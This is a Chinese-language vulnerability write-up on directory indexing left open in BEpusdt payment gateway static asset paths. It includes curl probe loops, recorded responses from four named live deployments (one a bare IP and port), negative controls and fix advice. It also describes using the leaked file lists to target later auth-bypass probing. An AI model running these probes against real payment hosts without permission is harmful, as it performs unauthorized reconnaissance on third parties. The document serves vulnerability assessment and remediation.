# BEpusdt 静态资源目录未关闭索引：四实例实测

## 0. 一句话

BEpusdt 的静态资源挂载点未关闭目录索引，零凭据直接 `GET .../assets/` 就返回 **200 + HTML 目录列表**。已实测四种形态：

- **形态 A（强）**：`/payment/assets/`、`/secure/assets/` 各返回 **1289B** 索引，逐条列出 `index-<hash>.js`、`vendor-<hash>.js`、字体图标 —— 等于白送管理端 SPA 的 chunk 清单与构建哈希。
- **形态 B（弱）**：CDN 反代域名，`/payment/assets/`、`/secure/assets/`、`/checkout/{official,langge}/assets/` 四前缀返回 **105–219B** 索引，只列第一层目录名。
- **形态 C（弱）**：**直接 IP + 高位端口** `http://<ip>:8090` 裸跑 BEpusdt，`/payment/assets/` → 200/105B、`/secure/assets/` → 200/175B；负控 `/payment/zzz_nope/` → 404/18B「404 page not found」坐实是真实 autoindex 而非 SPA fallback。
- **形态 D（弱，task#220 新增）**：`https://bepusdt.bei-bei.com`（CDN 反代），`/payment/assets/` → **200/209B**，列出 `css/ i18n/ img/ js/ locales/` 五个一级目录；`/secure/assets/` → 200/175B，列出 `css/ js/ svg/ ttf/`；二级 `/payment/assets/js/` → 404/0B。

四形态都足以证明「静态目录索引未关闭」，按各自边界定级（均 low）。

## 1. 前置条件

- 目标为 BEpusdt（v03413/BEpusdt，Go + Gin）。指纹：响应头 `Payment-Gateway: https://github.com/v03413/BEpusdt`，可经 `Server: cloudflare` / `nginx` 反代，也可直接 IP:8090 暴露。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization，纯只读 GET。
- `curl --noproxy '*'` 直连，或确认代理不改写回包；串行、间隔 ≥2–3s，避免触发反代频控。

## 2. 主判据（一条命令区分各形态）

```bash
H=${H:-http://<ip>:8090}     # 或 https://<bepusdt-host>
for p in /payment/assets/ /secure/assets/ /checkout/official/assets/ /checkout/langge/assets/ /assets/ /payment/zzz_nope/; do
  printf '%-34s ' "$p"
  curl -sS -k --noproxy '*' -o /tmp/o -w '%{http_code} %{size_download}B ' "$H$p"
  head -c 120 /tmp/o | tr -d '\n'; echo
  sleep 2
done
```

命中形态 A（bei-bei.shop 实例）：

```
/payment/assets/           200 1289B <!DOCTYPE html><html><head><meta charset="utf-8"><title>Index of ...
/secure/assets/            200 1289B <!DOCTYPE html>...
/assets/                   404
```

命中形态 B（ai-airdrop.com 实例）：

```
/payment/assets/            200 105B  <!doctype html>...<pre><a href="img/">img/</a></pre>
/secure/assets/             200 175B  <pre><a href="css/">css/</a><a href="js/">js/</a><a href="svg/">svg/</a><a href="ttf/">ttf/</a></pre>
/checkout/official/assets/  200 219B  css/ img/ js/ locales/ web3icons/
/checkout/langge/assets/    200 163B  css/ js/ web3icons/
/assets/                    404 18B "404 page not found"
/payment/zzz_nope/          404 18B "404 page not found"
```

命中形态 C（task#222 · 43.242.201.35:8090 实例）：

```
/payment/assets/      200 105B  <!doctype html><meta name="viewport" content="width=device-width"><pre><a href="img/">img/</a>
/secure/assets/       200 175B  <pre><a href="css/">css/</a><a href="js/">js/</a><a href="svg/">svg/</a><a href="ttf/">ttf/</a>
/payment/zzz_nope/    404 18B   "404 page not found"
```

命中形态 D（task#220 · bepusdt.bei-bei.com 实例）：

```
HTTP/2 200
content-type: text/html; charset=utf-8
payment-gateway: https://github.com/v03413/BEpusdt

GET /payment/assets/  200 209B
<!doctype html><meta name="viewport" content="width=device-width"><pre>
<a href="css/">css/</a><a href="i18n/">i18n/</a><a href="img/">img/</a><a href="js/">js/</a><a href="locales/">locales/</a></pre>

GET /secure/assets/   200 175B
<pre><a href="css/">css/</a><a href="js/">js/</a><a href="svg/">svg/</a><a href="ttf/">ttf/</a></pre>

GET /payment/assets/js/  404 0B
```

判据：**200 + body 中以 `<a href="xxx"` / `<a href="xxx/"` 形式出现目录条目**即成立。体积只决定形态强弱，不是判据。

## 3. 为什么有的部署列、有的不列（源码级判据）

源码 v1.23.6 `app/router/static.go` 有两条静态挂载分支：

- `initCustomPayment`：`e.StaticFS("/payment/assets", http.Dir(filepath.Join(customPath, "assets")))` —— `http.Dir` 是磁盘目录实现，**天然响应目录索引请求**；只要部署把 `payment_static_path` 指到磁盘自定义静态目录，就会列出目录。
- `initDefaultPayment`：`http.FS(subFS(static.Payment, ...))` —— 走 `embed.FS` 子文件系统，不支持目录列举，取不到目录内容。

所以：**`/payment/assets/` 能列目录 ⇒ 该实例配置了 `payment_static_path`，走磁盘自定义静态目录分支**（前端定制 / 换皮部署的常见结果）；默认 embed 部署通常不列。这条可解释「同产品不同实例表现不一致」，也说明命中不是误报；同时可借体积判断前端是否做过 i18n 等定制（209B = 5 个目录含 `i18n/`，105B = 仅 `img/`）。

## 4. 形态 A 能拿到什么

遍历返回的 `<a href="...">`，可得 `/secure/assets/index-<hash>.js`、`vendor-<hash>.js`、`*.woff2`、`logo.svg` 等。拉主 chunk 后 grep：

- 管理端前端路由（`/secure/#/dashboard`、`/secure/#/orders` …）；
- 后端 API 前缀与端点字面量（`/api/v1/...`）；
- 表单字段名与状态机枚举，用于后续鉴权缺口探测时构造合法请求。

**注意分寸**：chunk 里出现 `admin` 之类字面量只能说明前端结构，不能当作非预期证据；要另打接口做 401/404 对照（同产品已有负面情报：管理端弱凭据不可测，`/api/auth/login` 被 secureRoute 会话门拦在 bcrypt 之前）。

## 5. 形态 B / C / D 能确认什么

- 多个挂载前缀同时 200，证明**收银端与管理端的静态目录结构、以及多套收银皮肤（official / langge）的品牌部署布局**匿名可见。
- 不能拿到 chunk 名/构建哈希 —— 实测子目录纵深全部被封：

```bash
for p in /secure/assets/js/ /secure/assets/css/ /secure/assets/svg/ /payment/assets/img/ /payment/assets/js/ \
         /checkout/official/assets/js/ /checkout/langge/assets/js/; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}B\n" "$H$p"
done
# 全部 404，Content-Length: 0
```

**关键校正**：「子目录列举 404 且 Content-Length: 0」**不等于目录内为空**。同一实例上 `/payment/assets/img/favicon.ico` → **200 / 15086B `image/vnd.microsoft.icon`**，说明文件按名可取，只是列举被关。想判断目录里有没有东西，要用已知文件名去猜，不能靠子目录 404 下结论。

## 6. 阴性对照（必做）

```bash
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/payment/zzz_nope/"
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/assets/"
```

两者应为 404（实测均为 18B `404 page not found`）。若随机路径也返回同样的目录体，说明是全局 SPA fallback / catch-all，本条不成立。

## 7. 失败时的常见原因

1. **把 SPA fallback 当成目录索引**：body 里没有 `<a href="...">` 条目而只有 `<div id="app">`，就是 fallback。
2. **前缀用错**：BEpusdt 静态资源挂在 `/payment/`、`/secure/`、`/checkout/<skin>/` 下；直接打 `/assets/` 通常 404（这恰好是很好的负控）。
3. **反代关掉了 index**：nginx `autoindex off` / `try_files` 兜底会返回 404/403 —— 此时改看主 HTML 里引用的 `index-<hash>.js` 能否直接取。
4. **WAF/频控**：若所有路径一致 403 或 TLS 被重置，先换直连（`--noproxy '*'`）、放慢到 3–5s 再试，别立刻判阴性。
5. **经代理导致回包被改写**：表现为全部 404 或体积异常一致 —— 这是最常见的假阴性来源。本类 CDN 域（如 bepusdt.<brand>.com）的流量可能根本不进平台代理录制（traffic_search 返回「无匹配流量」），必须直连复测。
6. **嵌合在默认 embed 分支**：见 §3，`http.FS(embed)` 本来就不列目录，此时列不出来属正常，不代表漏洞被修复。

## 8. 影响边界

- 形态 A：管理端 SPA 静态布局 + chunk 清单 + 构建哈希泄露。
- 形态 B/C/D：仅各类前缀的第一层目录名与多皮肤部署结构泄露；无文件名、无构建哈希、无后台壳。
- 四形态**均未**取得配置、密钥、订单或账号数据。严重度 low：单靠本条不能形成访问控制突破，价值在于把后续 `/secure/*`、`/api/*`、`/checkout/*` 的探测从盲打变成定向。
- 处置建议：Gin 静态路由不要目录挂载，改显式文件白名单；反代层关闭 `autoindex`；管理端与收银端静态资源分离部署；若必须用自定义静态目录，用 `http.FS` 包装而非 `http.Dir`。

## 9. 复现记录

- 形态 A：2026-11-11，https://bepusdt.bei-bei.shop，/payment/assets/ 与 /secure/assets/ 各 1289B 完整 chunk 清单（task#221 / finding 2418）。
- 形态 B：2026-11-12 16:19 GMT，https://bepusdt.ai-airdrop.com，窗口 105/175/219/163B，共 20 发（task#203 / finding 3103）。
- 形态 C：2026-11-12 16:20–16:27 UTC，http://43.242.201.35:8090，curl 7.x `--noproxy '*'` 串行 ≥3s，105B / 175B，负控 404/18B（task#222 / finding 3110）。
- 形态 D：2026-11-12 23:16–23:26 UTC，https://bepusdt.bei-bei.com，curl 8.x `--noproxy '*' -m 20` 串行 sleep 3、零 Cookie，/payment/assets/ 200/209B（css i18n img js locales）、/secure/assets/ 200/175B（css js svg ttf）、/payment/assets/js/ 404/0B；响应头 `payment-gateway: https://github.com/v03413/BEpusdt`；原始 hdr/body 落盘（task#220 / finding 3441）。